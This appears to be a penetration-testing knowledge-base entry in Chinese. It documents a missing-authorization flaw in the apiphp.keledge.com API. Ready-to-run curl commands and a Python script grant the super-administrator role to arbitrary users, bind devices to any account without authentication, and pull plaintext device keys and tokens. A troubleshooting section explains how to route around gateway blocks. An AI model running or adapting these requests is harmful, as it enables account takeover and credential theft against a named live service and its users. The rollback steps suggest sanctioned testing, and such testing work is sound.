# apiphp.keledge.com /v1/api/user-role/update 对象级鉴权缺失（角色任意分配）

## 影响
- 任意后台管理员（UserType=1，非超管即可）可给「任意 UserId」写入/解绑任意 roleIds，包括内置「超级管理员」。
- 目标用户不限于本机构：跨机构用户同样返回操作成功。
- 可对平台唯一超管账号（超管 UserId 通常为小整数，如 9999）直接挂上超级管理员角色，或反向解绑（拒绝服务/权限破坏）。
- 关联面：/v1/api/device/bind 无任何鉴权，可将新设备绑定到任意 UserId；/v1/api/device/list 的小写 `userId` 参数是生效的定向过滤，无鉴权即可导出该用户全部设备凭据（DeviceKey/DeviceToken 明文）。

## 前置条件
1. 一个后台管理员 AccessToken（UserType=1 即可，不需要超管）；来源见 KB「admin.keledge.com 后台管理员弱凭据接管」。
2. 公共参数：deviceToken（任意 uuid 格式即可）、AppId=1。
3. 知道目标 UserId 与角色 Id；角色 Id 可用 role/list 枚举（内置超级管理员多为 Id=3，以实测为准）。

公共参数示例：
```
accessToken=<管理员AccessToken>
deviceToken=<任意uuid，如 37db5e4b-ede8-4b9d-8ad6-e18e2d0e8ef5>
AppId=1
```

## 步骤 1：枚举角色，确认内置超管角色 Id
```bash
curl -sk "https://apiphp.keledge.com/v1/api/role/list?accessToken=$AT&deviceToken=$DT&AppId=1"
```
判据：HTTP 200，body 含 `"Success":true`，`Data.ItemList[]` 中出现形如 `{"Id":3,"Title":"超级管理员"}` 的条目。

## 步骤 2：给目标用户写入超级管理员角色（关键请求）
```bash
curl -sk -X POST "https://apiphp.keledge.com/v1/api/user-role/update" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "accessToken=$AT&deviceToken=$DT&AppId=1&userId=<目标UserId>&roleIds=3"
```
成立判据（三选二即可确认）：
- 响应 `{"Success":true,"Code":200,"Description":"操作成功","Data":null}`；
- 换一个跨机构 UserId 仍是同样的成功响应（说明没有做机构归属校验）；
- 回读 `user-role/list` 出现该 role。

## 步骤 3：回读验证写入真实落地
```bash
curl -sk "https://apiphp.keledge.com/v1/api/user-role/list?accessToken=$AT&deviceToken=$DT&AppId=1&userId=<目标UserId>"
```
判据：`Data.RecordCount` 从 0 变为 1，`ItemList[0].Id == 3`（或含 `ExternalId`）。仅看 update 的 200 不够，必须回读。

## 步骤 4：解绑回滚（验证可逆 + 归属证明）
```bash
curl -sk -X POST "https://apiphp.keledge.com/v1/api/user-role/update" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "accessToken=$AT&deviceToken=$DT&AppId=1&userId=<目标UserId>&roleIds="
```
判据：仍返回操作成功；随后 `user-role/list` 的 RecordCount 回到 0。这一步同时证明前面的写入确实由本接口产生。

## 关联面：/v1/api/device/bind 零鉴权伪造「设备-用户」绑定
不带任何 accessToken / Cookie / 签名：
```bash
curl -sk -X POST "https://apiphp.keledge.com/v1/api/device/bind" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "UserId=<目标UserId>&DeviceKey=<任意串>&DeviceToken=<新uuid>&AppId=6&Title=<标记>&PlatformType=4"
```
判据：200 且 `Data` 回显新 Id / UserId / DeviceKey / DeviceToken。

写后核对（RecordCount 自增 + 首条即新建记录）：
```bash
curl -sk "https://apiphp.keledge.com/v1/api/device/list?ps=3&userId=<目标UserId>"
```
读取该用户名下设备凭据（明文）：
```bash
curl -sk "https://apiphp.keledge.com/v1/api/device/list?ps=20&userId=<目标UserId>"
```
判据：`Data.ItemList[].DeviceKey` / `DeviceToken` 明文可见，且 `UserId` 全为该目标用户。
注意：参数名必须是小写 `userId`；大写 `USERID` 会被忽略，走全量兜底（表现为 RecordCount 千万级），会误导判断。

## 批量/脚本骨架
```python
import json, urllib.request, urllib.parse

BASE = "https://apiphp.keledge.com"
AT   = "<管理员AccessToken>"
DT   = "37db5e4b-ede8-4b9d-8ad6-e18e2d0e8ef5"
APP  = "1"

def req(path, data=None):
    url = BASE + path
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        r = urllib.request.Request(url, data=body,
              headers={"Content-Type": "application/x-www-form-urlencoded"})
    else:
        r = urllib.request.Request(url)
    return json.loads(urllib.request.urlopen(r, timeout=20).read())

def common(**kw):
    d = {"accessToken": AT, "deviceToken": DT, "AppId": APP}
    d.update(kw); return d

# 1) 角色清单
roles = req("/v1/api/role/list?" + urllib.parse.urlencode(common()))
print([ (i["Id"], i["Title"]) for i in roles["Data"]["ItemList"] ])

# 2) 赋权（先小范围、单个 userId，随后必须回滚）
print(req("/v1/api/user-role/update", common(userId="<目标UserId>", roleIds="3")))

# 3) 回读
print(req("/v1/api/user-role/list?" + urllib.parse.urlencode(common(userId="<目标UserId>"))))

# 4) 回滚
print(req("/v1/api/user-role/update", common(userId="<目标UserId>", roleIds="")))
```

## 失败时的常见原因
- 返回 `Success:false` / 401 / 提示未登录：AccessToken 过期或不是 UserType=1 管理员；公共参数 deviceToken/AppId 缺失。
- update 返回成功但 list 为空：roleId 不存在（先跑 role/list 确认 Id），或看错了 userId 大小写。
- list 的 RecordCount 是千万级：参数写成了大写 `USERID` 或没带上，走了全量兜底。
- device/bind 返回已存在：DeviceToken 已被占用；同一 DeviceToken 换 UserId 不会改归属，需用新 uuid 新建设备。
- 目标站点前置网关校验签名：本链走的是 apiphp 直连，若被 302/403 拦截，改用 admin.keledge.com 网关（AppId=6，kezhi_admin 签名）转发同名接口。